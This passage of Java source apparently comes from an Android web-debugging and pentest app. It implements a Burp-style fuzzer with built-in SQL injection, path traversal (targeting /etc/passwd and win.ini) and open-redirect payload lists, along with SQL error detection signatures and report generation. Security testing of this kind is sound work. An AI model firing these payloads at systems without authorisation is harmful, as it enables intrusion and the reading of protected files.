                try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
                String body = "";
                if (in != null) {
                    java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                    byte[] chunk = new byte[8192];
                    int read, total = 0;
                    while ((read = in.read(chunk)) != -1 && total < 256 * 1024) { buf.write(chunk, 0, read); total += read; }
                    in.close();
                    body = new String(buf.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
                }
                java.util.regex.Matcher gm = java.util.regex.Pattern.compile("<meta[^>]+name=[\"']generator[\"'][^>]+content=[\"']([^\"']+)[\"']", java.util.regex.Pattern.CASE_INSENSITIVE).matcher(body);
                if (gm.find()) generator = gm.group(1);
                String lower = body.toLowerCase(java.util.Locale.ROOT);
                if (lower.contains("wp-content") || lower.contains("wp-includes")) libs.add("WordPress");
                if (lower.contains("drupal")) libs.add("Drupal");
                if (lower.contains("joomla")) libs.add("Joomla");
                if (lower.contains("jquery")) libs.add("jQuery");
                if (lower.contains("angular")) libs.add("Angular");
                if (lower.contains("vue")) libs.add("Vue");
                if (lower.contains("react")) libs.add("React");
                if (lower.contains("bootstrap")) libs.add("Bootstrap");
                if (lower.contains("laravel")) libs.add("Laravel");
            } catch (Exception e) {
                error = e.getMessage();
            } finally {
                if (conn != null) conn.disconnect();
            }
            final String fServer = server, fPowered = poweredBy, fGen = generator, fError = error;
            final java.util.ArrayList<String> fLibs = libs;
            runOnUiThread(() -> {
                techAnalyzing = false;
                if (fError != null) techResults = "No se pudo analizar: " + fError;
                else {
                    StringBuilder out = new StringBuilder("Tecnologías detectadas en " + shortUrl(target) + ":\n");
                    out.append("• Servidor: ").append(fServer == null ? "no declarado" : fServer).append("\n");
                    out.append("• X-Powered-By: ").append(fPowered == null ? "no declarado" : fPowered).append("\n");
                    out.append("• Generador: ").append(fGen == null ? "no declarado" : fGen).append("\n");
                    out.append("• Librerías/CMS: ").append(fLibs.isEmpty() ? "ninguna detectada" : String.join(", ", fLibs));
                    techResults = out.toString();
                }
                termPrint("→ " + (fError != null ? ("error: " + fError) : ("Server: " + (fServer == null ? "?" : fServer) + " · " + (fLibs.isEmpty() ? "sin librerías" : String.join(", ", fLibs)))), fError != null ? Color.rgb(255, 120, 120) : Color.rgb(215, 220, 230));
                if (activePanel.equals("RECON")) renderNow();
            });
        }).start();
    }

    private void showReportPanel() {
        addPanelText("Reporte · hallazgos", NEON_BLUE_HEADING);
        addPanelText("Todo lo que encontraron el escaneo automático y el Intruso, en un solo lugar, listo para copiar o compartir.", Color.LTGRAY);
        int total = scanFindings.size() + intruderFindings.size();
        // v3.3 (E): resumen arriba con conteos por severidad.
        addPanelText("Resumen: puntos probados " + coverageTested.size() + "  •  reflejos distintos " + scanReflected + "  •  ejecución XSS " + scanVuln + "  •  hallazgos " + total + " (ALTO " + countScanFindings("[ALTO]") + " · MEDIO " + countScanFindings("[MEDIO]") + " · INFO " + countScanFindings("[INFO]") + " · BAJO " + countScanFindings("[BAJO]") + ")", Color.WHITE);
        if (total == 0) addPanelText("Aún no hay hallazgos. Ejecuta el escaneo automático en OWASP o un ataque en el Intruso.", Color.LTGRAY);
        else {
            StringBuilder out = new StringBuilder();
            if (!scanFindings.isEmpty()) {
                out.append("Del escaneo:\n");
                for (String f : scanFindings) out.append("• ").append(f).append("\n");
            }
            if (!intruderFindings.isEmpty()) {
                if (out.length() > 0) out.append("\n");
                out.append("Del Intruso:\n");
                for (String f : intruderFindings) out.append("• ").append(f).append("\n");
            }
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        // v3.3 (E): CSP con su valor real y cobertura/WAF aparte, no
        // como hallazgos en la lista.
        if (cspResults != null || scanCspValue != null) {
            addPanelText("CSP\n" + (cspResults != null ? cspResults : "Valor: " + (scanCspValue == null ? "ausente" : scanCspValue)), Color.rgb(215, 220, 230));
        }
        if (scanWafNote != null) addPanelText("Cobertura / WAF\n• " + scanWafNote + " (cobertura del escaneo, no un hallazgo)", Color.rgb(215, 220, 230));
        // v3.5 (FZZ): resumen de la comprobación segura en el panel.
        if (fzzReconDone || fzzSafeExecuted) addPanelText("FZZ · comprobación segura\n• Recon: " + (fzzReconProfile == null ? "pendiente" : fzzReconProfile) + "\n• Solicitudes: " + fzzSafeRequests + " · indicadores: " + fzzFindings.size() + " (alta " + fzzConfidenceCount("alta") + " · media " + fzzConfidenceCount("media") + " · baja " + fzzConfidenceCount("baja") + ")", Color.rgb(215, 220, 230));
        if (paramMinerUrl != null && (!paramMinerResults.isEmpty() || paramMinerStatus != null)) addPanelText("Param Miner\n• " + (paramMinerStatus == null ? "sin escaneo" : paramMinerStatus), Color.rgb(215, 220, 230));
        addPanelButton("Copiar reporte", v -> {
            String text = buildReportText();
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            cm.setPrimaryClip(ClipData.newPlainText("Reporte BrowserDebug", text));
            Toast.makeText(this, "Reporte copiado", Toast.LENGTH_SHORT).show();
        });
        addPanelButton("Compartir reporte", v -> {
            Intent intent = new Intent(Intent.ACTION_SEND);
            intent.setType("text/plain");
            intent.putExtra(Intent.EXTRA_SUBJECT, "Reporte BrowserDebug");
            intent.putExtra(Intent.EXTRA_TEXT, buildReportText());
            startActivity(Intent.createChooser(intent, "Compartir reporte"));
        });
        addPanelButton("Exportar registros (consola/red)", v -> exportRecords());
        addPanelButton("Limpiar hallazgos", v -> { clearScanFindings(); intruderFindings.clear(); renderNow(); });
        showTombstoneSection();
    }

    // Tombstones (v3.8): lista los archivos guardados en files/tombstones/
    // (cierres nativos del proceso y renderer del WebView). Tocar un
    // archivo muestra solo las primeras 100 líneas: un tombstone completo
    // puede pesar más de 700 KB y nunca se vuelca entero en el panel.
    private void showTombstoneSection() {
        addPanelText("Tombstones", NEON_BLUE_HEADING);
        java.io.File dir = tombstoneDir();
        java.io.File[] files = dir.listFiles();
        if (files == null || files.length == 0) {
            addPanelText("Sin tombstones guardados. En Android 12+ el sistema entrega el tombstone del propio proceso al arrancar; el renderer del WebView se registra al morir. En una build DEBUG puedes forzar un crash nativo desde la Terminal para probar.", Color.LTGRAY);
        } else {
            java.util.Arrays.sort(files, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
            addPanelText(files.length + " archivo(s) guardado(s) en files/tombstones/", Color.WHITE);
            int shown = 0;
            for (java.io.File f : files) {
                if (shown >= MAX_TOMBSTONES) break;
                final String name = f.getName();
                String date = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(new java.util.Date(f.lastModified()));
                addPanelButton((name.equals(tombstonePreviewName) ? "● " : "") + name + " · " + formatFileSize(f.length()) + " · " + date, v -> {
                    tombstonePreviewName = name.equals(tombstonePreviewName) ? null : name;
                    renderNow();
                });
                shown++;
            }
            if (tombstonePreviewName != null) showTombstonePreview(new java.io.File(dir, tombstonePreviewName));
        }
        addPanelButton("Actualizar tombstones", v -> renderNow());
        addPanelButton("Borrar tombstones", v -> {
            java.io.File[] all = tombstoneDir().listFiles();
            int deleted = 0;
            if (all != null) for (java.io.File f : all) if (f.delete()) deleted++;
            tombstonePreviewName = null;
            Toast.makeText(this, "Tombstones borrados: " + deleted, Toast.LENGTH_SHORT).show();
            renderNow();
        });
    }

    private void showTombstonePreview(java.io.File file) {
        if (file == null || !file.exists()) { tombstonePreviewName = null; return; }
        int totalLines = 0;
        StringBuilder out = new StringBuilder();
        try (java.io.BufferedReader r = new java.io.BufferedReader(new java.io.FileReader(file))) {
            String line;
            while ((line = r.readLine()) != null) {
                totalLines++;
                if (totalLines <= TOMBSTONE_PREVIEW_LINES) out.append(line).append("\n");
            }
        } catch (Exception e) {
            addPanelText("No se pudo leer " + file.getName() + ": " + e.getMessage(), Color.rgb(255, 120, 120));
            return;
        }
        addPanelText("Vista previa · " + file.getName(), Color.WHITE);
        addPanelText(out.toString(), Color.rgb(215, 220, 230));
        if (totalLines > TOMBSTONE_PREVIEW_LINES) {
            addPanelText("Mostrando las primeras " + TOMBSTONE_PREVIEW_LINES + " de " + totalLines + " líneas. El archivo completo está en files/tombstones/" + file.getName() + ".", Color.LTGRAY);
        } else {
            addPanelText(totalLines + " líneas en total.", Color.LTGRAY);
        }
    }

    private String buildReportText() {
        StringBuilder out = new StringBuilder();
        out.append("BrowserDebug · reporte de hallazgos\n");
        out.append("URL: ").append(webView.getUrl() == null ? "sin página" : webView.getUrl()).append("\n");
        out.append("Fecha: ").append(new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(new java.util.Date())).append("\n");
        // v3.3 (E): resumen arriba con puntos probados, reflejos
        // distintos, confirmados y conteo por severidad.
        out.append("Resumen: puntos probados ").append(coverageTested.size())
           .append(" · reflejos distintos ").append(scanReflected)
           .append(" · confirmados (ALTO) ").append(scanVuln)
           .append(" · ALTO ").append(countScanFindings("[ALTO]"))
           .append(" · MEDIO ").append(countScanFindings("[MEDIO]"))
           .append(" · INFO ").append(countScanFindings("[INFO]"))
           .append(" · BAJO ").append(countScanFindings("[BAJO]")).append("\n\n");
        if (scanFindings.isEmpty() && intruderFindings.isEmpty()) out.append("Sin hallazgos.\n");
        if (!scanFindings.isEmpty()) {
            out.append("Del escaneo automático:\n");
            for (String f : scanFindings) out.append("- ").append(f).append("\n");
            out.append("\n");
        }
        if (scanCspValue != null || cspResults != null) {
            out.append("CSP:\n");
            out.append("Valor: ").append(scanCspValue == null ? "ausente" : scanCspValue).append("\n");
            if (scanCspValue != null) out.append(cspDirectives(scanCspValue));
            out.append("\n");
        }
        if (scanWafNote != null) {
            out.append("Cobertura / sin bloqueo detectado:\n");
            out.append("- WAF: ").append(scanWafNote).append("\n\n");
        }
        // v3.5 (FZZ): sección con formato de FZZ. Se genera también
        // sin hallazgos, como evidencia de que la comprobación se
        // ejecutó (fecha, modo, perfil de recon, firmas base,
        // parámetros candidatos, solicitudes y conteo por confianza).
        if (fzzReconDone || fzzSafeExecuted || !fzzSastFindings.isEmpty()) {
            out.append("FZZ · comprobación segura:\n");
            out.append("Modo: recon + auto-parámetros + safe-checks (cargas no destructivas, solo indicadores)\n");
            if (fzzReconProfile != null) out.append(fzzReconProfile).append("\n");
            out.append("Firmas base: ").append(fzzBaselineSignatures.isEmpty() ? "ninguna" : android.text.TextUtils.join(", ", fzzBaselineSignatures)).append("\n");
            out.append("Parámetros candidatos: ").append(fzzAutoParamsDone ? (fzzAutoParams.isEmpty() ? "ninguno" : android.text.TextUtils.join(", ", fzzAutoParams)) : "no descubiertos").append("\n");
            out.append("Solicitudes: ").append(fzzSafeRequests).append(" (máx. ").append(fzzSafeMaxRequests).append(") · confianza alta ").append(fzzConfidenceCount("alta")).append(" · media ").append(fzzConfidenceCount("media")).append(" · baja ").append(fzzConfidenceCount("baja")).append("\n");
            if (fzzFindings.isEmpty() && fzzSafeExecuted) out.append("Sin indicadores: la comprobación se ejecutó sin hallazgos.\n");
            else for (String f : fzzFindings) out.append("- ").append(f).append("\n");
            if (!fzzSastFindings.isEmpty()) {
                out.append("SAST (bundles, solo indicadores):\n");
                for (String f : fzzSastFindings) out.append("- ").append(f).append("\n");
            }
            out.append("\n");
        }
        if (!intruderFindings.isEmpty()) {
            out.append("Del Intruso:\n");
            for (String f : intruderFindings) out.append("- ").append(f).append("\n");
            out.append("\n");
        }
        if (paramMinerUrl != null && (!paramMinerResults.isEmpty() || paramMinerStatus != null)) {
            out.append("Param Miner (v3.10):\n");
            out.append("URL: ").append(paramMinerUrl).append(" · canario: ").append(paramMinerCanary == null ? "-" : paramMinerCanary).append("\n");
            out.append("Línea base: HTTP ").append(paramMinerBaselineCode).append(" · ").append(paramMinerBaselineLen).append(" B · solicitudes: ").append(paramMinerRequests).append("\n");
            for (java.util.Map.Entry<String, String> e : paramMinerResults.entrySet()) {
                String s = paramMinerSource.get(e.getKey());
                out.append("- ").append(e.getKey()).append(" [").append(s == null ? "?" : s).append("]: ").append(e.getValue()).append("\n");
                String ev = paramMinerEvidence.get(e.getKey());
                if (ev != null) out.append("  evidencia: ").append(ev).append("\n");
            }
            if (!paramMinerOmittedList.isEmpty()) out.append("Omitidos POST: ").append(android.text.TextUtils.join(", ", paramMinerOmittedList)).append("\n");
            out.append("\n");
        }
        out.append("Nota: las pruebas se hicieron desde el teléfono contra el objetivo cargado. Los hallazgos de ejecución XSS se confirmaron con alert capturado; los de reflejo o error requieren confirmación manual.");
        return out.toString();
    }

    private void showIntruderPanel() {
        addPanelText("Intruso · fuzzing estilo Burp", NEON_BLUE_HEADING);
        addPanelText("Ataca los parámetros GET de la página cargada con una o dos listas de payloads, en el modo que elijas, con varios hilos a la vez. Compara cada respuesta con la original: marca REFLEJADO si el cuerpo devuelve el payload, y errores de base de datos o de ruta si aparecen. La ejecución de JavaScript no se ve aquí (la petición directa no tiene motor JS): se confirma en el probador de la pestaña JS o en el escaneo.", Color.LTGRAY);
        addPanelText("Parámetro a atacar", Color.WHITE);
        EditText paramInput = paramEditText(intruderParam, "q");
        paramInput.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { intruderParam = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        panelContent.addView(paramInput, new LinearLayout.LayoutParams(-1, dp(40)));
        addPanelText("Modo de ataque", Color.WHITE);
        String[] modeKeys = {"sniper", "battering", "pitchfork", "cluster"};
        String[] modeLabels = {"Sniper", "Battering ram", "Pitchfork", "Cluster bomb"};
        for (int i = 0; i < modeKeys.length; i++) {
            final String key = modeKeys[i];
            addPanelButton((intruderMode.equals(key) ? "● " : "") + modeLabels[i], v -> { intruderMode = key; renderNow(); });
        }
        addPanelText(intruderModeDescription(intruderMode), Color.LTGRAY);
        addPanelText("Puntos de inyección (parámetros GET de la página cargada)", Color.WHITE);
        java.util.ArrayList<String> pagePoints = intruderPagePoints();
        if (pagePoints.isEmpty()) {
            addPanelText("Sin parámetros GET en la página cargada: escribe el parámetro arriba o carga una página con parámetros.", Color.LTGRAY);
        } else {
            for (String p : pagePoints) {
                final String point = p;
                addPanelButton((intruderPoints.contains(point) ? "● " : "") + point, v -> { if (intruderPoints.contains(point)) intruderPoints.remove(point); else intruderPoints.add(point); renderNow(); });
            }
            addPanelButton("Seleccionar todos", v -> { intruderPoints.addAll(pagePoints); renderNow(); });
        }
        addPanelText("Lista de payloads", Color.WHITE);
        String[] listKeys = {"xss", "sqli", "traversal", "redirect", "custom"};
        String[] listLabels = {"XSS", "SQLi", "Path traversal", "Redirección abierta", "Personalizada"};
        for (int i = 0; i < listKeys.length; i++) {
            final String key = listKeys[i];
            addPanelButton((intruderList.equals(key) ? "● " : "") + listLabels[i] + " (" + intruderPayloads(key).size() + ")", v -> { intruderList = key; renderNow(); });
        }
        if (intruderList.equals("custom")) {
            addPanelText("Un payload por línea", Color.LTGRAY);
            EditText customInput = panelEditText(intruderCustom, "payload1\npayload2", 72);
            customInput.addTextChangedListener(new android.text.TextWatcher() {
                public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
                public void onTextChanged(CharSequence s, int st, int before, int count) { intruderCustom = s.toString(); }
                public void afterTextChanged(android.text.Editable e) { }
            });
        }
        if (intruderMode.equals("pitchfork") || intruderMode.equals("cluster")) {
            addPanelText("Lista 2 (segundo punto)", Color.WHITE);
            for (int i = 0; i < listKeys.length; i++) {
                final String key = listKeys[i];
                addPanelButton((intruderList2.equals(key) ? "● " : "") + listLabels[i] + " (" + intruderPayloadsForList(key, intruderCustom2).size() + ")", v -> { intruderList2 = key; renderNow(); });
            }
            if (intruderList2.equals("custom")) {
                addPanelText("Un payload por línea", Color.LTGRAY);
                EditText customInput2 = panelEditText(intruderCustom2, "usuario1\nusuario2", 72);
                customInput2.addTextChangedListener(new android.text.TextWatcher() {
                    public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
                    public void onTextChanged(CharSequence s, int st, int before, int count) { intruderCustom2 = s.toString(); }
                    public void afterTextChanged(android.text.Editable e) { }
                });
            }
        }
        addPanelText("Hilos concurrentes", Color.WHITE);
        int[] threadOptions = {1, 2, 4};
        for (int t : threadOptions) {
            final int threads = t;
            addPanelButton((intruderThreads == threads ? "● " : "") + threads + (threads == 1 ? " hilo" : " hilos"), v -> { intruderThreads = threads; renderNow(); });
        }
        addPanelText("Base: " + (repeaterMethod == null || repeaterMethod.trim().isEmpty() ? "GET" : repeaterMethod.trim()) + " " + shortUrl(intruderBaseUrl()), Color.LTGRAY);
        addPanelButton(intruderRunning ? "Detener ataque" : "Iniciar ataque", v -> { if (intruderRunning) intruderRunning = false; else runIntruder(); });
        addPanelButton("Ver en Terminal", v -> { activePanel = "TERMINAL"; renderNow(); });
        if (intruderStatus != null) addPanelText(intruderStatus, Color.WHITE);
        if (!intruderResults.isEmpty()) {
            StringBuilder out = new StringBuilder("Resultados (base: HTTP " + intruderBaselineStatus + " · " + intruderBaselineLength + " B):\n");
            for (String[] row : intruderResults) out.append(row[0]).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        if (!intruderFindings.isEmpty()) {
            StringBuilder out = new StringBuilder("Hallazgos del Intruso:\n");
            for (String f : intruderFindings) out.append("• ").append(f).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
    }

    private java.util.ArrayList<String> intruderPayloads(String key) {
        return intruderPayloadsForList(key, intruderCustom);
    }

    private java.util.ArrayList<String> intruderPayloadsForList(String key, String customText) {
        java.util.ArrayList<String> out = new java.util.ArrayList<>();
        if (key.equals("xss")) {
            out.addAll(xssLibraryAlertPayloads());
        } else if (key.equals("sqli")) {
            out.add("'");
            out.add("\"");
            out.add("' OR '1'='1");
            out.add("\" OR \"1\"=\"1");
            out.add("1' OR '1'='1");
            out.add("' OR 1=1--");
            out.add("1; SELECT 1");
            out.add("' UNION SELECT 1,2,3--");
            out.add("admin'--");
            out.add("1' AND '1'='2");
        } else if (key.equals("traversal")) {
            out.add("../");
            out.add("../../");
            out.add("../../../etc/passwd");
            out.add("..%2f..%2f..%2fetc%2fpasswd");
            out.add("....//....//etc/passwd");
            out.add("/etc/passwd");
            out.add("..\\..\\windows\\win.ini");
        } else if (key.equals("redirect")) {
            out.add("https://example.com");
            out.add("//example.com");
            out.add("https://evil.example.com");
            out.add("http://127.0.0.1");
            out.add("/\\example.com");
        } else if (key.equals("custom")) {
            if (customText != null) {
                for (String line : customText.split("\n")) {
                    String t = line.trim();
                    if (!t.isEmpty()) out.add(t);
                }
            }
        }
        return out;
    }

    private String intruderBaseUrl() {
        String base = repeaterUrl == null ? "" : repeaterUrl.trim();
        if (base.isEmpty() && webView.getUrl() != null) base = webView.getUrl();
        if (!base.matches("^[a-zA-Z][a-zA-Z0-9+.-]*://.*")) base = "https://" + base;
        return base;
    }

    private String intruderRequestUrl(String baseUrl, java.util.Map<String, String> values) {
        int q = baseUrl.indexOf('?');
        String base = q >= 0 ? baseUrl.substring(0, q) : baseUrl;
        java.util.LinkedHashMap<String, String> params = new java.util.LinkedHashMap<>();
        if (q >= 0) {
            String query = baseUrl.substring(q + 1);
            int h = query.indexOf('#');
            if (h >= 0) query = query.substring(0, h);
            for (String pair : query.split("&")) {
                if (pair.isEmpty()) continue;
                int eq = pair.indexOf('=');
                try {
                    params.put(eq >= 0 ? java.net.URLDecoder.decode(pair.substring(0, eq), "UTF-8") : pair, eq >= 0 ? java.net.URLDecoder.decode(pair.substring(eq + 1), "UTF-8") : "");
                } catch (Exception ignored) { }
            }
        }
        for (String[] p : repeaterParams) params.put(p[0], p[1] == null ? "" : p[1]);
        if (values != null) params.putAll(values);
        StringBuilder out = new StringBuilder(base);
        boolean first = true;
        for (java.util.Map.Entry<String, String> e : params.entrySet()) {
            try {
                out.append(first ? '?' : '&');
                first = false;
                out.append(java.net.URLEncoder.encode(e.getKey(), "UTF-8")).append('=').append(java.net.URLEncoder.encode(e.getValue(), "UTF-8"));
            } catch (Exception ignored) { }
        }
        return out.toString();
    }

    private String[] intruderSend(String baseUrl, java.util.Map<String, String> values) {
        long start = System.currentTimeMillis();
        int code = -1;
        int length = 0;
        String body = "";
        java.net.HttpURLConnection conn = null;
        try {
            String url = values == null ? buildRepeaterUrl(baseUrl) : intruderRequestUrl(baseUrl, values);
            String method = repeaterMethod == null || repeaterMethod.trim().isEmpty() ? "GET" : repeaterMethod.trim().toUpperCase(java.util.Locale.ROOT);
            conn = (java.net.HttpURLConnection) new java.net.URL(url).openConnection();
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(15000);
            conn.setRequestMethod(method);
            conn.setInstanceFollowRedirects(true);
            java.util.LinkedHashMap<String, String> headers = new java.util.LinkedHashMap<>();
            for (String line : (repeaterHeaders == null ? "" : repeaterHeaders).split("\n")) {
                int colon = line.indexOf(':');
                if (colon > 0) headers.put(line.substring(0, colon).trim(), line.substring(colon + 1).trim());
            }
            if (!hasHeader(headers, "User-Agent")) headers.put("User-Agent", intruderUa == null ? "BrowserDebug" : intruderUa);
            if (!hasHeader(headers, "Cookie")) {
                String cookies = android.webkit.CookieManager.getInstance().getCookie(url);
                if (cookies != null && !cookies.isEmpty()) headers.put("Cookie", cookies);
            }
            byte[] bodyBytes = (repeaterBody == null ? "" : repeaterBody).getBytes(java.nio.charset.StandardCharsets.UTF_8);
            boolean hasBody = bodyBytes.length > 0 && (method.equals("POST") || method.equals("PUT") || method.equals("PATCH") || method.equals("DELETE"));
            if (hasBody) {
                if (!hasHeader(headers, "Content-Type")) headers.put("Content-Type", "application/x-www-form-urlencoded");
                conn.setDoOutput(true);
            }
            for (java.util.Map.Entry<String, String> e : headers.entrySet()) conn.setRequestProperty(e.getKey(), e.getValue());
            if (hasBody) {
                conn.setFixedLengthStreamingMode(bodyBytes.length);
                java.io.OutputStream out = conn.getOutputStream();
                out.write(bodyBytes);
                out.close();
            }
            code = conn.getResponseCode();
            java.io.InputStream in;
            try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
            if (in != null) {
                java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                byte[] chunk = new byte[8192];
                int read, total = 0;
                while ((read = in.read(chunk)) != -1 && total < 64 * 1024) { buf.write(chunk, 0, read); total += read; }
                in.close();
                byte[] raw = buf.toByteArray();
                length = raw.length;
                body = new String(raw, java.nio.charset.StandardCharsets.UTF_8);
            }
        } catch (Exception ignored) { } finally { if (conn != null) conn.disconnect(); }
        return new String[]{String.valueOf(code), String.valueOf(length), String.valueOf((int) (System.currentTimeMillis() - start)), body};
    }

    private String shortPayload(String p) {
        if (p == null) return "";
        return p.length() > 40 ? p.substring(0, 40) + "…" : p;
    }

    private static final String[] SQL_ERROR_SIGNS = {"you have an error in your sql syntax", "warning: mysql", "mysql_fetch", "ora-01756", "unclosed quotation mark", "supplied argument is not a valid mysql", "microsoft ole db provider", "sqlstate[", "pg_query", "sqlite3"};

    private boolean containsSqlError(String lowerBody) {
        for (String s : SQL_ERROR_SIGNS) if (lowerBody.contains(s)) return true;
        return false;
    }

    private static final class IntruderAttack {
        final int index;
        final java.util.LinkedHashMap<String, String> values;
        final String label;
        IntruderAttack(int index, java.util.LinkedHashMap<String, String> values, String label) {
            this.index = index;
            this.values = values;
            this.label = label;
        }
    }

    private String intruderModeLabel() {
        switch (intruderMode) {
            case "battering": return "Battering ram";
            case "pitchfork": return "Pitchfork";
            case "cluster": return "Cluster bomb";
            default: return "Sniper";
        }
    }

    private String intruderModeDescription(String mode) {
        switch (mode) {
            case "battering": return "Battering ram: el mismo valor de la lista en todos los puntos a la vez, una petición por valor.";
            case "pitchfork": return "Pitchfork: una lista por punto, en paralelo por índice (útil para pares usuario/contraseña). Se detiene en la lista más corta.";
            case "cluster": return "Cluster bomb: todas las combinaciones entre la lista 1 (puntos impares) y la lista 2 (puntos pares). Máx. 100 peticiones.";
            default: return "Sniper: una lista de valores en un único punto a la vez; con varios puntos, recorre la lista en cada uno.";
        }
    }

    // Puntos de inyección de la página cargada: parámetros GET de la URL
    // actual más los descubiertos por la cobertura, en orden.
    private java.util.ArrayList<String> intruderPagePoints() {
        java.util.LinkedHashSet<String> all = new java.util.LinkedHashSet<>();
        String pageUrl = webView.getUrl();
        if (pageUrl != null) {
            try { all.addAll(Uri.parse(pageUrl).getQueryParameterNames()); } catch (Exception ignored) { }
        }
        for (String p : coverageGetParams) all.add(p);
        String single = intruderParam == null ? "" : intruderParam.trim();
        if (!single.isEmpty()) all.add(single);
        return new java.util.ArrayList<>(all);
    }

    private java.util.ArrayList<String> intruderSelectedPoints() {
        java.util.ArrayList<String> out = new java.util.ArrayList<>();
        for (String p : intruderPagePoints()) if (intruderPoints.contains(p)) out.add(p);
        if (out.isEmpty()) {
            String single = intruderParam == null ? "" : intruderParam.trim();
            if (single.isEmpty() && !repeaterParams.isEmpty()) single = repeaterParams.get(0)[0];
            if (!single.isEmpty()) out.add(single);
        }
        return out;
    }

    private java.util.ArrayList<IntruderAttack> buildIntruderPlan(java.util.ArrayList<String> points, java.util.ArrayList<String> list1, java.util.ArrayList<String> list2) {
        java.util.ArrayList<IntruderAttack> plan = new java.util.ArrayList<>();
        int idx = 1;
        if (intruderMode.equals("battering")) {
            for (String v : list1) {
                java.util.LinkedHashMap<String, String> m = new java.util.LinkedHashMap<>();
                for (String p : points) m.put(p, v);
                plan.add(new IntruderAttack(idx++, m, "«" + shortPayload(v) + "» en " + points.size() + " punto(s)"));
            }
        } else if (intruderMode.equals("pitchfork")) {
            int n = Math.min(list1.size(), list2.size());
            for (int i = 0; i < n; i++) {
                java.util.LinkedHashMap<String, String> m = new java.util.LinkedHashMap<>();
                for (int j = 0; j < points.size(); j++) m.put(points.get(j), (j % 2 == 0) ? list1.get(i) : list2.get(i));
                plan.add(new IntruderAttack(idx++, m, "par " + (i + 1) + ": «" + shortPayload(list1.get(i)) + "» / «" + shortPayload(list2.get(i)) + "»"));
            }
        } else if (intruderMode.equals("cluster")) {
            for (String v1 : list1) {
                for (String v2 : list2) {
                    java.util.LinkedHashMap<String, String> m = new java.util.LinkedHashMap<>();
                    for (int j = 0; j < points.size(); j++) m.put(points.get(j), (j % 2 == 0) ? v1 : v2);
                    plan.add(new IntruderAttack(idx++, m, "«" + shortPayload(v1) + "» × «" + shortPayload(v2) + "»"));
                }
            }
        } else {
            for (String p : points) {
                for (String v : list1) {
                    java.util.LinkedHashMap<String, String> m = new java.util.LinkedHashMap<>();
                    m.put(p, v);
                    plan.add(new IntruderAttack(idx++, m, "«" + p + "» = «" + shortPayload(v) + "»"));
                }
            }
        }
        return plan;
    }

    private void runIntruder() {
        java.util.ArrayList<String> points = intruderSelectedPoints();
        if (points.isEmpty()) { Toast.makeText(this, "Escribe el parámetro a atacar", Toast.LENGTH_SHORT).show(); return; }
        java.util.ArrayList<String> list1 = intruderPayloads(intruderList);
        if (list1.isEmpty()) { Toast.makeText(this, "La lista de payloads está vacía", Toast.LENGTH_SHORT).show(); return; }
        java.util.ArrayList<String> list2 = intruderPayloadsForList(intruderList2, intruderCustom2);
        if ((intruderMode.equals("pitchfork") || intruderMode.equals("cluster")) && list2.isEmpty()) { Toast.makeText(this, "La lista 2 está vacía", Toast.LENGTH_SHORT).show(); return; }
        java.util.ArrayList<IntruderAttack> plan = buildIntruderPlan(points, list1, list2);
        if (plan.isEmpty()) { Toast.makeText(this, "El plan de ataque está vacío", Toast.LENGTH_SHORT).show(); return; }
        boolean trimmed = false;
        if (plan.size() > 100) { plan = new java.util.ArrayList<>(plan.subList(0, 100)); trimmed = true; }
        intruderRunning = true;
        intruderResults.clear();
        intruderFindings.clear();
        intruderBaselineStatus = -1;
        intruderBaselineLength = -1;
        intruderStatus = "Atacando (" + intruderModeLabel() + ") " + points.size() + " punto(s) · " + plan.size() + " peticiones" + (trimmed ? " (plan recortado a 100)" : "") + " · " + intruderThreads + (intruderThreads == 1 ? " hilo" : " hilos") + "…";
        renderNow();
        final java.util.ArrayList<IntruderAttack> fPlan = plan;
        final String base = intruderBaseUrl();
        intruderUa = webView.getSettings().getUserAgentString();
        final int fThreads = intruderThreads;
        final int fTotal = plan.size();
        final int fPoints = points.size();
        new Thread(() -> {
            String[] baseRes = intruderSend(base, null);
            int baseCode;
            try { baseCode = Integer.parseInt(baseRes[0]); } catch (Exception e) { baseCode = -1; }
            int baseLen;
            try { baseLen = Integer.parseInt(baseRes[1]); } catch (Exception e) { baseLen = -1; }
            intruderBaselineStatus = baseCode;
            intruderBaselineLength = baseLen;
            termPrint("$ intruso (" + intruderMode + ") " + fPoints + " punto(s) · " + fTotal + " peticiones · " + fThreads + " hilos → " + shortUrl(base), NEON_BLUE);
            runOnUiThread(() -> { if (activePanel.equals("REPETIDOR")) renderNow(); });
            java.util.concurrent.ExecutorService pool = java.util.concurrent.Executors.newFixedThreadPool(fThreads);
            java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(fPlan.size());
            java.util.concurrent.atomic.AtomicInteger done = new java.util.concurrent.atomic.AtomicInteger(0);
            for (IntruderAttack a : fPlan) {
                final IntruderAttack attack = a;
                pool.execute(() -> {
                    try {
                        if (intruderRunning) intruderAttackOnce(base, attack, fTotal, done);
                    } finally {
                        latch.countDown();
                    }
                    try { Thread.sleep(300); } catch (InterruptedException ignored) { }
                });
            }
            pool.shutdown();
            try { latch.await(); } catch (InterruptedException ignored) { }
            intruderRunning = false;
            runOnUiThread(() -> {
                intruderStatus = "Ataque terminado: " + intruderResults.size() + " peticiones, " + intruderFindings.size() + " hallazgos.";
                termPrint("$ intruso terminado: " + intruderResults.size() + " peticiones, " + intruderFindings.size() + " hallazgos", Color.rgb(105, 205, 150));
                if (activePanel.equals("REPETIDOR")) renderNow();
            });
        }).start();
    }

